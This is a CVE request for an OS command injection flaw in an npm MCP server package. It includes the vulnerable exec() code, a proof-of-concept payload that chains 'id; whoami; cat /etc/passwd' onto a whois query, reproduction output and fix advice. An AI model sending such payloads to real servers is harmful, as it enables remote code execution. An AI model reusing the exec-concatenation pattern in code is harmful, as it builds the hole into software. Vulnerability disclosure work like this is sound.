# CNA 提交材料（CVE 申请用）

## 一、请求类型
New CVE ID request（新漏洞编号申请）

## 二、漏洞基础信息

| 字段 | 值 |
|---|---|
| Vulnerability type | CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection') |
| Affected vendor | iflow-mcp (npm scope) |
| Affected product | @iflow-mcp/basit-devbe-local-mcp-server |
| Affected version | 2.0.0 (and all prior; it is the only/latest published version) |
| Ecosystem | npm (Node.js) |
| Attack vector | Network (Streamable HTTP transport, `POST /mcp`) |
| Attack complexity | Low |
| Privileges required | None (development mode default: no auth) |
| User interaction | None (or indirect prompt injection) |
| Impact | High — Remote Code Execution (RCE) with server process privileges |
| CVSS 3.1 (suggested) | 9.8 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H) — or 9.1 if requiring auth |

## 三、Root Cause

Multiple MCP tool handlers build shell command strings by directly concatenating attacker-controlled tool arguments, then execute them with `child_process.exec()` (defaults to `shell: true`). No input validation, escaping, or allowlist is applied.

Affected tools and their injected parameters:
- `whois` — `query`
- `which` — `command`
- `ping` — `host`
- `traceroute` — `host`
- `dns_lookup` — `host`
- `port_scan` — `host`
- `disk_usage` — `path` (double-quoted, bypassable via `"`)

## 四、Proof of Concept (deterministic, reproduced)

Vulnerable code path (`dist/utils/shell.js`):
```javascript
import { exec } from "child_process";
import { promisify } from "util";
export const execAsync = promisify(exec); // exec => shell:true
```

Vulnerable tool (`dist/tools/network/whois.js`):
```javascript
const { stdout } = await execAsync(`whois ${query} 2>&1`, { timeout: 10000 });
```

Exploit: submit a `tools/call` for `whois` with:
```json
{"query": "example.com; id; whoami; cat /etc/passwd"}
```

The server executes:
```bash
whois example.com; id; whoami; cat /etc/passwd 2>&1
```

Reproduced locally on macOS (Node 22). Injected `echo VULN_CONFIRMED; id` produced:
```
VULN_CONFIRMED
uid=501(...) gid=20(...) ...
```
confirming arbitrary command execution with command output reflected back to the client.

## 五、Mitigation / Fix

1. Replace `exec()` with `execFile()`/`spawn()` using argument arrays and `shell: false`.
2. Apply per-parameter allowlist validation:
   - host → `^[A-Za-z0-9.\-:]{1,255}$`
   - port → `z.number().int().min(1).max(65535)`
   - query/command → strict domain/IP allowlist or no shell at all
3. Enforce `MCP_AUTH_TOKEN` in all environments (currently only enforced when `NODE_ENV=production`).
4. Run as non-root, container-isolated, with egress restrictions.

## 六、References / Related

- Vendor / maintainer: basit-devBE (Mohammed Basit Abdul), GitHub `basit-devBE/Local-MCP`, email `basitmohammed362@gmail.com`.
- Disclosure attempt to maintainer: emailed basitmohammed362@gmail.com (2026-11-19; awaiting response).
- Note: the npm package is published under the `@iflow-mcp` scope; mirror accounts `chatflowdev` / `qystart` also republish this code in bulk — the original author is basit-devBE.

## 七、Discoverer / Credit

Discovered by [your name / handle]. Discovery date: 2026-11-19.
